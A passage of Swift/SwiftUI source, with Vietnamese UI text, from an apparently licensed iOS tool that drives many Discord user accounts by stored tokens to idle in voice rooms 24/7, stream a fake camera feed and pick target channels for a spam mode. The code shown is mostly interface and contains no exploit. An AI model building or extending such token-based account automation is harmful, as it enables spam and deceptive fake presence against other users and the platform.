                        Image(systemName: media.isStaticImage ? "photo.fill" : (media.isAudioOnly ? "music.note" : "film.fill"))
                            .font(.system(size: 14, weight: .bold))
                            .foregroundColor(.red)
                            .frame(width: 30, height: 30)
                            .background(Color.red.opacity(0.14))
                            .clipShape(RoundedRectangle(cornerRadius: 8, style: .continuous))

                        VStack(alignment: .leading, spacing: 1) {
                            Text(media.title)
                                .font(.caption.bold())
                                .lineLimit(1)
                            Text(media.isStaticImage ? "Ảnh HD Loop ∞ • Chạy nền 0% GPU" : (media.isAudioOnly ? "Chế độ Nhạc + Màn hình đen" : "Full Video Loop ∞ • Chạy nền 0% GPU"))
                                .font(.system(size: 10))
                                .foregroundStyle(.secondary)
                        }

                        Spacer()

                        Button {
                            voiceRoom.clearStreamMedia()
                        } label: {
                            Image(systemName: "xmark.circle.fill")
                                .font(.system(size: 18))
                                .foregroundStyle(.secondary)
                        }
                    }

                    VoiceStudioUI.cacheReadinessView(status: voiceRoom.streamCacheStatus, accent: .red)
                }
                .padding(10)
                .background(Color(UIColor.tertiarySystemGroupedBackground))
                .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))
            } else {
                Text("Chưa chọn file Stream — bật nút để phát mẫu ảo hoặc chọn file bên dưới.")
                    .font(.caption)
                    .foregroundStyle(.secondary)
                    .padding(.vertical, 2)
            }

            HStack(spacing: 7) {
                Button {
                    activeSheet = .streamPhoto
                } label: {
                    HStack(spacing: 5) {
                        Image(systemName: "photo.on.rectangle.angled")
                        Text("App Ảnh")
                    }
                    .font(.caption.bold())
                    .frame(maxWidth: .infinity)
                    .padding(.vertical, 9)
                    .background(LinearGradient(colors: [.red, .orange], startPoint: .leading, endPoint: .trailing))
                    .foregroundColor(.white)
                    .clipShape(RoundedRectangle(cornerRadius: 11, style: .continuous))
                }

                Button {
                    activeSheet = .streamMedia
                } label: {
                    HStack(spacing: 5) {
                        Image(systemName: "folder.badge.plus")
                        Text("Tệp")
                    }
                    .font(.caption.bold())
                    .padding(.horizontal, 12)
                    .padding(.vertical, 9)
                    .background(Color.red.opacity(0.14))
                    .foregroundColor(.red)
                    .clipShape(RoundedRectangle(cornerRadius: 11, style: .continuous))
                }

                Button {
                    voiceRoom.selectVirtualMedia(.virtualCamPattern, forStream: true)
                } label: {
                    Text("🌈 Mẫu Ảo")
                        .font(.caption.bold())
                        .padding(.horizontal, 11)
                        .padding(.vertical, 9)
                        .background(Color(UIColor.tertiarySystemGroupedBackground))
                        .foregroundColor(.primary)
                        .clipShape(RoundedRectangle(cornerRadius: 11, style: .continuous))
                }

                Button {
                    voiceRoom.selectVirtualMedia(.virtualBlackScreen, forStream: true)
                } label: {
                    Text("⬛ Đen")
                        .font(.caption.bold())
                        .padding(.horizontal, 11)
                        .padding(.vertical, 9)
                        .background(Color(UIColor.tertiarySystemGroupedBackground))
                        .foregroundColor(.primary)
                        .clipShape(RoundedRectangle(cornerRadius: 11, style: .continuous))
                }
            }
        }
    }
}

private struct VoiceTreoFakeCamCard: View {
    @EnvironmentObject var voiceRoom: VoiceRoomManager
    @Binding var activeSheet: VoiceRoomActiveSheet?

    var body: some View {
        let isCamActive = voiceRoom.isRunning && voiceRoom.isCamEnabled
        VoiceStudioUI.card(
            borderColor: isCamActive ? Color.purple.opacity(0.45) : (voiceRoom.isCamEnabled ? Color.purple.opacity(0.22) : Color.primary.opacity(0.07)),
            borderWidth: isCamActive ? 1.5 : 1
        ) {
            HStack(spacing: 11) {
                VoiceStudioUI.iconSquircle(systemName: "video.fill", colors: [Color.purple, Color.pink], size: 38)
                VStack(alignment: .leading, spacing: 2) {
                    HStack(spacing: 6) {
                        Text("Fake Cam")
                            .font(.system(size: 16, weight: .bold, design: .rounded))
                        VoiceStudioUI.microBadge(isCamActive ? "● CAM ON" : "SONG SONG", bg: isCamActive ? .purple : Color.purple.opacity(0.14), fg: isCamActive ? .white : .purple)
                    }
                    Text("Camera ảo phát hình song song với Go Live")
                        .font(.caption2)
                        .foregroundStyle(.secondary)
                        .lineLimit(1)
                }
                Spacer()
                Toggle("", isOn: Binding(
                    get: { voiceRoom.isCamEnabled },
                    set: { voiceRoom.setCamEnabled($0) }
                ))
                .labelsHidden()
                .tint(.purple)
            }

            if let media = voiceRoom.camMedia {
                VStack(alignment: .leading, spacing: 8) {
                    HStack(spacing: 10) {
                        Image(systemName: media.isStaticImage ? "photo.fill" : "camera.fill")
                            .font(.system(size: 14, weight: .bold))
                            .foregroundColor(.purple)
                            .frame(width: 30, height: 30)
                            .background(Color.purple.opacity(0.14))
                            .clipShape(RoundedRectangle(cornerRadius: 8, style: .continuous))

                        VStack(alignment: .leading, spacing: 1) {
                            Text(media.title)
                                .font(.caption.bold())
                                .lineLimit(1)
                            Text(media.isStaticImage ? "Camera Ảo Ảnh HD Loop ∞ • Chạy nền 0% GPU" : "Camera Ảo Full Video Loop ∞ • Chạy nền 0% GPU")
                                .font(.system(size: 10))
                                .foregroundStyle(.secondary)
                        }

                        Spacer()

                        Button {
                            voiceRoom.clearCamMedia()
                        } label: {
                            Image(systemName: "xmark.circle.fill")
                                .font(.system(size: 18))
                                .foregroundStyle(.secondary)
                        }
                    }

                    VoiceStudioUI.cacheReadinessView(status: voiceRoom.camCacheStatus, accent: .purple)
                }
                .padding(10)
                .background(Color(UIColor.tertiarySystemGroupedBackground))
                .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))
            } else {
                Text("Chưa chọn file Fake Cam — có thể bật song song với Go Live Stream.")
                    .font(.caption)
                    .foregroundStyle(.secondary)
                    .padding(.vertical, 2)
            }

            HStack(spacing: 7) {
                Button {
                    activeSheet = .camPhoto
                } label: {
                    HStack(spacing: 5) {
                        Image(systemName: "photo.on.rectangle.angled")
                        Text("App Ảnh")
                    }
                    .font(.caption.bold())
                    .frame(maxWidth: .infinity)
                    .padding(.vertical, 9)
                    .background(LinearGradient(colors: [.purple, .pink], startPoint: .leading, endPoint: .trailing))
                    .foregroundColor(.white)
                    .clipShape(RoundedRectangle(cornerRadius: 11, style: .continuous))
                }

                Button {
                    activeSheet = .camMedia
                } label: {
                    HStack(spacing: 5) {
                        Image(systemName: "folder.badge.plus")
                        Text("Tệp")
                    }
                    .font(.caption.bold())
                    .padding(.horizontal, 12)
                    .padding(.vertical, 9)
                    .background(Color.purple.opacity(0.14))
                    .foregroundColor(.purple)
                    .clipShape(RoundedRectangle(cornerRadius: 11, style: .continuous))
                }

                Button {
                    voiceRoom.selectVirtualMedia(.virtualCamPattern, forStream: false)
                } label: {
                    Text("🌈 Mẫu Ảo")
                        .font(.caption.bold())
                        .padding(.horizontal, 11)
                        .padding(.vertical, 9)
                        .background(Color(UIColor.tertiarySystemGroupedBackground))
                        .foregroundColor(.primary)
                        .clipShape(RoundedRectangle(cornerRadius: 11, style: .continuous))
                }

                Button {
                    voiceRoom.selectVirtualMedia(.virtualBlackScreen, forStream: false)
                } label: {
                    Text("⬛ Đen")
                        .font(.caption.bold())
                        .padding(.horizontal, 11)
                        .padding(.vertical, 9)
                        .background(Color(UIColor.tertiarySystemGroupedBackground))
                        .foregroundColor(.primary)
                        .clipShape(RoundedRectangle(cornerRadius: 11, style: .continuous))
                }
            }
        }
    }
}

private struct VoiceTreoActionCard: View {
    @EnvironmentObject var app: AppState
    @EnvironmentObject var voiceRoom: VoiceRoomManager

    var body: some View {
        let activeList = VoiceStudioUI.activeTokens(in: app)
        let singleList = VoiceStudioUI.singleTokenList(in: app)

        if voiceRoom.isRunning {
            Button {
                voiceRoom.stopTreo()
            } label: {
                HStack(spacing: 10) {
                    Image(systemName: "stop.circle.fill")
                        .font(.system(size: 20, weight: .bold))
                    Text("RỜI PHÒNG / DỪNG TREO")
                        .font(.system(size: 15, weight: .heavy, design: .rounded))
                }
                .foregroundColor(.white)
                .frame(maxWidth: .infinity)
                .padding(.vertical, 16)
                .background(LinearGradient(colors: [Color(red: 0.90, green: 0.16, blue: 0.22), Color(red: 0.72, green: 0.10, blue: 0.16)], startPoint: .leading, endPoint: .trailing))
                .clipShape(RoundedRectangle(cornerRadius: 16, style: .continuous))
                .shadow(color: Color.red.opacity(0.35), radius: 10, y: 5)
            }
        } else {
            let canStart = (!voiceRoom.targetChannelId.isEmpty || voiceRoom.selectedChannel != nil) && !activeList.isEmpty
            Button {
                let channelId = !voiceRoom.targetChannelId.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty
                    ? voiceRoom.targetChannelId.trimmingCharacters(in: .whitespacesAndNewlines)
                    : (voiceRoom.selectedChannel?.id ?? "")
                guard !channelId.isEmpty else { return }

                let tokensToUse = voiceRoom.multiTokenMode ? activeList : singleList
                guard !tokensToUse.isEmpty else { return }

                Task {
                    guard await LicenseManager.shared.authorizeFeature(.voice) else {
                        await MainActor.run {
                            voiceRoom.addLog("❌ Xác thực bản quyền Treo Voice trên Cloudflare thất bại!")
                        }
                        return
                    }
                    // Không gọi REST GET /channels/{id} trước khi mở Gateway; nếu chưa chọn sẵn Server, Gateway READY sẽ tự trích xuất Guild ID trực tiếp.
                    let initialGid = (voiceRoom.selectedChannel?.id == channelId) ? (voiceRoom.selectedGuild?.id ?? "") : ""
                    let cName = (voiceRoom.selectedChannel?.id == channelId) ? (voiceRoom.selectedChannel?.displayName ?? channelId) : channelId
                    await MainActor.run {
                        voiceRoom.startTreo(guildId: initialGid, channelId: channelId, channelName: cName, tokens: tokensToUse)
                    }
                }
            } label: {
                HStack(spacing: 10) {
                    Image(systemName: "play.fill")
                        .font(.system(size: 17, weight: .bold))
                    Text("BẮT ĐẦU TREO ROOM 24/7")
                        .font(.system(size: 15, weight: .heavy, design: .rounded))
                }
                .foregroundColor(.white)
                .frame(maxWidth: .infinity)
                .padding(.vertical, 16)
                .background(
                    canStart
                    ? LinearGradient(colors: [Color(red: 0.36, green: 0.34, blue: 0.96), Color(red: 0.62, green: 0.28, blue: 0.95)], startPoint: .leading, endPoint: .trailing)
                    : LinearGradient(colors: [Color.gray.opacity(0.6), Color.gray.opacity(0.5)], startPoint: .leading, endPoint: .trailing)
                )
                .clipShape(RoundedRectangle(cornerRadius: 16, style: .continuous))
                .shadow(color: canStart ? Color.indigo.opacity(0.38) : .clear, radius: 12, y: 6)
            }
            .disabled(!canStart)
        }
    }
}

private struct VoiceTreoSessionsCard: View {
    @EnvironmentObject var voiceRoom: VoiceRoomManager

    var body: some View {
        VoiceStudioUI.card {
            HStack(spacing: 10) {
                VoiceStudioUI.iconSquircle(systemName: "person.2.fill", colors: [Color.indigo, Color.cyan], size: 30)
                Text("Tài Khoản Trong Voice")
                    .font(.system(size: 15, weight: .bold, design: .rounded))
                Spacer()
                VoiceStudioUI.microBadge("\(voiceRoom.sessions.filter { $0.isJoined }.count)/\(voiceRoom.sessions.count) ONLINE", bg: Color.green.opacity(0.14), fg: .green)
            }

            VStack(spacing: 8) {
                ForEach(voiceRoom.sessions) { s in
                    let dotColor: Color = s.isVoiceUDPReady ? .green : (s.isJoined ? .green.opacity(0.7) : (s.isConnected ? .orange : .red))
                    HStack(spacing: 10) {
                        ZStack(alignment: .bottomTrailing) {
                            if let url = s.avatarURL {
                                AsyncImage(url: url) { img in img.resizable().scaledToFill() }
                                placeholder: { Circle().fill(.gray.opacity(0.3)) }
                                .frame(width: 36, height: 36)
                                .clipShape(Circle())
                            } else {
                                Circle()
                                    .fill(Color.indigo.opacity(0.2))
                                    .frame(width: 36, height: 36)
                                    .overlay(
                                        Text(String(s.username.prefix(1)).uppercased())
                                            .font(.caption.bold())
                                            .foregroundColor(.indigo)
                                    )
                            }
                            Circle()
                                .fill(dotColor)
                                .frame(width: 11, height: 11)
                                .overlay(Circle().stroke(Color(UIColor.secondarySystemGroupedBackground), lineWidth: 2))
                        }

                        VStack(alignment: .leading, spacing: 3) {
                            HStack(spacing: 5) {
                                Text(s.username)
                                    .font(.subheadline.bold())
                                    .lineLimit(1)
                                if s.premiumType == 1 || s.premiumType == 2 {
                                    VoiceStudioUI.microBadge("NITRO", bg: Color.pink.opacity(0.18), fg: .pink)
                                }
                                if s.isGoLiveActive {
                                    VoiceStudioUI.microBadge("LIVE", bg: .red)
                                }
                                if s.isFakeCamActive {
                                    VoiceStudioUI.microBadge("CAM", bg: .purple)
                                }
                                if s.isFakeGameActive {
                                    VoiceStudioUI.microBadge("GAME", bg: .green)
                                }
                            }
                            Text(s.lastLog.isEmpty ? (s.isJoined ? "Đang trong phòng" : "Đang kết nối...") : s.lastLog)
                                .font(.caption2)
                                .foregroundStyle(.secondary)
                                .lineLimit(1)
                        }

                        Spacer()
                    }
                    .padding(10)
                    .background(Color(UIColor.tertiarySystemGroupedBackground))
                    .clipShape(RoundedRectangle(cornerRadius: 13, style: .continuous))
                }
            }
        }
    }
}

// MARK: - VOICE GUILD & CHANNEL PICKER SHEET
struct VoiceGuildPickerSheet: View {
    var isForSpam: Bool = false
    @EnvironmentObject var app: AppState
    @EnvironmentObject var voiceRoom: VoiceRoomManager
    @EnvironmentObject var musicStream: MusicStreamManager
    @Environment(\.dismiss) var dismiss

    @State private var search = ""
    @State private var loadedGuilds: [Guild] = []
    @State private var isLoadingGuilds = false
    @State private var guildError: String? = nil
    @State private var loadedSignature = ""

    @State private var selectedGuild: Guild? = nil
    @State private var channels: [Channel] = []
    @State private var isLoadingChannels = false
    @State private var channelError: String? = nil

    @MainActor
    private var pickerTargetTokens: [TokenInfo] {
        if isForSpam {
            if musicStream.multiTokenMode {
                return VoiceStudioUI.activeTokens(in: app)
            }
            if let st = musicStream.selectedToken, st.isValid {
                return [st]
            }
            let custom = sanitizeDiscordToken(musicStream.customToken)
            if !custom.isEmpty {
                return [TokenInfo(token: custom, userId: extractUserId(from: custom) ?? "", username: "Custom Token", avatarHash: nil, isValid: true)]
            }
            return VoiceStudioUI.singleTokenList(in: app)
        } else {
            return voiceRoom.multiTokenMode
                ? VoiceStudioUI.activeTokens(in: app)
                : VoiceStudioUI.singleTokenList(in: app)
        }
    }

    @MainActor
    private var preferredGuildScope: FeatureScope {
        if isForSpam {
            return LicenseManager.shared.isFeatureUnlocked(.music) ? .music : .liveMic
        }
        return .voice
    }

    private func signature(for list: [TokenInfo]) -> String {
        list.map { sanitizeDiscordToken($0.token) }.filter { !$0.isEmpty }.joined(separator: "|")
    }

    var filteredGuilds: [Guild] {
        if search.isEmpty { return loadedGuilds }
        return loadedGuilds.filter { $0.name.localizedCaseInsensitiveContains(search) }
    }

    var body: some View {
        NavigationStack {
            Group {
                if let g = selectedGuild {
                    // Danh sách kênh Voice trong Server
                    List {
                        if isLoadingChannels {
                            HStack {
                                Spacer()
                                ProgressView("Đang tải danh sách Voice...")
                                Spacer()
                            }
                            .padding(.vertical, 12)
                        } else if channels.isEmpty {
                            VStack(spacing: 10) {
                                Text(channelError ?? "Không tìm thấy kênh Voice nào trong Server này")
                                    .font(.subheadline)
                                    .foregroundStyle(.secondary)
                                    .multilineTextAlignment(.center)
                                Button {
                                    loadChannels(for: g)
                                } label: {
                                    Label("Thử tải lại kênh Voice", systemImage: "arrow.clockwise")
                                        .font(.subheadline.bold())
                                }
                                .buttonStyle(.borderedProminent)
                            }
                            .frame(maxWidth: .infinity)
                            .padding(.vertical, 16)
                        } else {
                            ForEach(channels) { ch in
                                Button {
                                    if isForSpam {
                                        musicStream.selectedGuild = g
                                        musicStream.selectedChannel = ch
                                        musicStream.targetChannelId = ch.id
                                    } else {
                                        voiceRoom.selectedGuild = g
                                        voiceRoom.selectedChannel = ch
                                        voiceRoom.targetChannelId = ch.id
                                    }
                                    dismiss()
                                } label: {
                                    HStack {
                                        Image(systemName: "speaker.wave.2.fill").foregroundColor(.indigo)
                                        Text(ch.displayName).font(.subheadline.bold()).foregroundColor(.primary)
                                        Spacer()
                                        Image(systemName: "chevron.right").font(.caption).foregroundColor(.secondary)
                                    }
                                }
                            }
                        }
                    }
                    .refreshable {
                        await loadChannelsAsync(for: g)
                    }
                    .navigationTitle(g.name)
                    .toolbar {
                        ToolbarItem(placement: .cancellationAction) {
                            Button("Đổi Server") {
                                selectedGuild = nil
                                channels = []
                                channelError = nil
                            }
                        }
                        ToolbarItem(placement: .primaryAction) {
                            Button {
                                loadChannels(for: g)
                            } label: {
                                Image(systemName: "arrow.clockwise")
                            }
                            .disabled(isLoadingChannels)
                        }
                    }
                } else {
                    // Danh sách Server (tự động tải độc lập không cần vào trang Spam trước)
                    Group {
                        if isLoadingGuilds && loadedGuilds.isEmpty {
                            VStack(spacing: 12) {
                                ProgressView()
                                    .scaleEffect(1.15)
                                Text("Đang tải danh sách Server...")
                                    .font(.subheadline)
                                    .foregroundStyle(.secondary)
                            }
                            .frame(maxWidth: .infinity, maxHeight: .infinity)
                        } else if loadedGuilds.isEmpty {
                            VStack(spacing: 12) {
                                Image(systemName: "server.rack")
                                    .font(.system(size: 36, weight: .semibold))
                                    .foregroundStyle(.secondary)
                                Text(guildError ?? (pickerTargetTokens.count >= 2 ? "Các Token đang chọn không có Server chung." : "Không tìm thấy Server nào trên Token này."))
                                    .font(.subheadline)
                                    .foregroundStyle(.secondary)
                                    .multilineTextAlignment(.center)
                                    .padding(.horizontal, 24)
                                if !pickerTargetTokens.isEmpty {
                                    Button {
                                        Task { await loadGuilds(force: true) }
                                    } label: {
                                        Label("Tải lại Server", systemImage: "arrow.clockwise")
                                            .font(.subheadline.bold())
                                    }
                                    .buttonStyle(.borderedProminent)
                                }
                            }
                            .frame(maxWidth: .infinity, maxHeight: .infinity)
                        } else {
                            List {
                                if pickerTargetTokens.count >= 2 {
                                    HStack(spacing: 8) {
                                        Image(systemName: "person.3.fill").foregroundStyle(.indigo)
                                        Text("\(pickerTargetTokens.count) token • \(loadedGuilds.count) Server chung")
                                            .font(.caption.bold())
                                            .foregroundStyle(.indigo)
                                        Spacer()
                                    }
                                    .listRowBackground(Color.indigo.opacity(0.08))
                                }
                                ForEach(filteredGuilds) { g in
                                    Button {
                                        selectedGuild = g
                                        loadChannels(for: g)
                                    } label: {
                                        HStack(spacing: 12) {
                                            if let icon = g.icon, !AppEndpoints.cdnIcons.isEmpty,
                                               let url = URL(string: "\(AppEndpoints.cdnIcons)/\(g.id)/\(icon).png?size=64") {
                                                AsyncImage(url: url) { img in img.resizable().scaledToFill() }
                                                placeholder: { Circle().fill(.gray) }
                                                .frame(width: 36, height: 36).clipShape(Circle())
                                            } else {
                                                Circle().fill(.gray.opacity(0.3)).frame(width: 36, height: 36)
                                                    .overlay(Text(String(g.name.prefix(1))).font(.subheadline.bold()))
                                            }
                                            Text(g.name).font(.subheadline.bold()).foregroundStyle(.primary)
                                            Spacer()
                                            Image(systemName: "chevron.right").font(.caption).foregroundColor(.secondary)
                                        }
                                    }
                                }
                            }
                            .refreshable {
                                await loadGuilds(force: true)
                            }
                        }
                    }
                    .searchable(text: $search, prompt: "Tìm kiếm Server...")
                    .navigationTitle("Chọn Server")
                    .toolbar {
                        ToolbarItem(placement: .cancellationAction) {
                            Button("Đóng") { dismiss() }
                        }
                        ToolbarItem(placement: .primaryAction) {
                            Button {
                                Task { await loadGuilds(force: true) }
                            } label: {
                                if isLoadingGuilds {
                                    ProgressView()
                                } else {
                                    Image(systemName: "arrow.clockwise")
                                }
                            }
                            .disabled(isLoadingGuilds || pickerTargetTokens.isEmpty)
                        }
                    }
                }
            }
            .navigationBarTitleDisplayMode(.inline)
        }
        .task {
            await loadGuilds(force: false)
        }
        .universalKeyboardDismiss()
    }

    @MainActor
    private func loadGuilds(force: Bool) async {
        let targets = pickerTargetTokens
        let sig = signature(for: targets)
        guard !targets.isEmpty else {
            loadedGuilds = []
            loadedSignature = ""
            guildError = "Chưa có Token Live. Vào tab Tokens để thêm/chọn ít nhất 1 Token đang sống."
            return
        }

        // Nếu AppState đã tải sẵn danh sách cho đúng tập token này và người dùng không bấm làm mới -> hiển thị tức thì!
        let appSelected = app.tokens.filter { app.selectedTokenIds.contains($0.id) && $0.isValid }
        let appSig = signature(for: appSelected)
        if !force && !app.multiGuilds.isEmpty && !appSig.isEmpty && appSig == sig {
            loadedGuilds = app.multiGuilds
            loadedSignature = sig
            guildError = nil
            return
        }
        if !force && !loadedGuilds.isEmpty && loadedSignature == sig {
            return
        }

        isLoadingGuilds = true
        guildError = nil
        let res = await app.fetchGuilds(for: targets, preferredScope: preferredGuildScope, forceRefresh: force)
        loadedGuilds = res.guilds
        guildError = res.error
        loadedSignature = sig
        isLoadingGuilds = false
    }

    @MainActor
    private func loadChannels(for g: Guild) {
        Task {
            await loadChannelsAsync(for: g)
        }
    }

    @MainActor
    private func loadChannelsAsync(for g: Guild) async {
        var candidateTokens: [String] = []
        for t in pickerTargetTokens where t.isValid {
            let clean = sanitizeDiscordToken(t.token)
            if !clean.isEmpty && !candidateTokens.contains(clean) {
                candidateTokens.append(clean)
            }
        }
        if let at = app.activeToken, at.isValid {
            let clean = sanitizeDiscordToken(at.token)
            if !clean.isEmpty && !candidateTokens.contains(clean) {
                candidateTokens.append(clean)
            }
        }
        for t in app.tokens where t.isValid {
            let clean = sanitizeDiscordToken(t.token)
            if !clean.isEmpty && !candidateTokens.contains(clean) {
                candidateTokens.append(clean)
            }
        }
        guard !candidateTokens.isEmpty else {
            channels = []
            channelError = "Chưa có Token Live để tải danh sách kênh Voice."
            return
        }

        isLoadingChannels = true
        channelError = nil

        let lic = LicenseManager.shared
        var scopeOrder: [FeatureScope] = []
        if isForSpam {
            if lic.isFeatureUnlocked(.music) { scopeOrder.append(.music) }
            if lic.isFeatureUnlocked(.liveMic) { scopeOrder.append(.liveMic) }
        } else {
            if lic.isFeatureUnlocked(.voice) { scopeOrder.append(.voice) }
        }
        if lic.isFeatureUnlocked(.spam) { scopeOrder.append(.spam) }
        if lic.isFeatureUnlocked(.treoNgon) { scopeOrder.append(.treoNgon) }
        if lic.isFeatureUnlocked(.fakeTyping) { scopeOrder.append(.fakeTyping) }

        var resolvedScope: FeatureScope? = nil
        for s in scopeOrder {
            if await lic.authorizeFeature(s),
               RemoteFeatureVault.shared.makeURL(scope: s, route: \.guild_channels, replacements: ["guild_id": g.id]) != nil {
                resolvedScope = s
                break
            }
        }
        guard let finalScope = resolvedScope else {
            channels = []
            channelError = "Không thể xác thực quyền tải kênh Voice từ máy chủ."
            isLoadingChannels = false
            return
        }

        for tok in candidateTokens {
            let cli = DiscordClient(token: tok, scope: finalScope)
            if let all = try? await cli.getAllChannels(guildId: g.id) {
                let vcs = all.filter { $0.type == 2 || $0.type == 13 }.sorted { ($0.position ?? 0) < ($1.position ?? 0) }
                channels = vcs
                channelError = vcs.isEmpty ? "Không tìm thấy kênh Voice nào trong Server này." : nil
                isLoadingChannels = false
                return
            }
        }

        channels = []
        channelError = "Không tải được danh sách kênh Voice của Server này."
        isLoadingChannels = false
    }
}
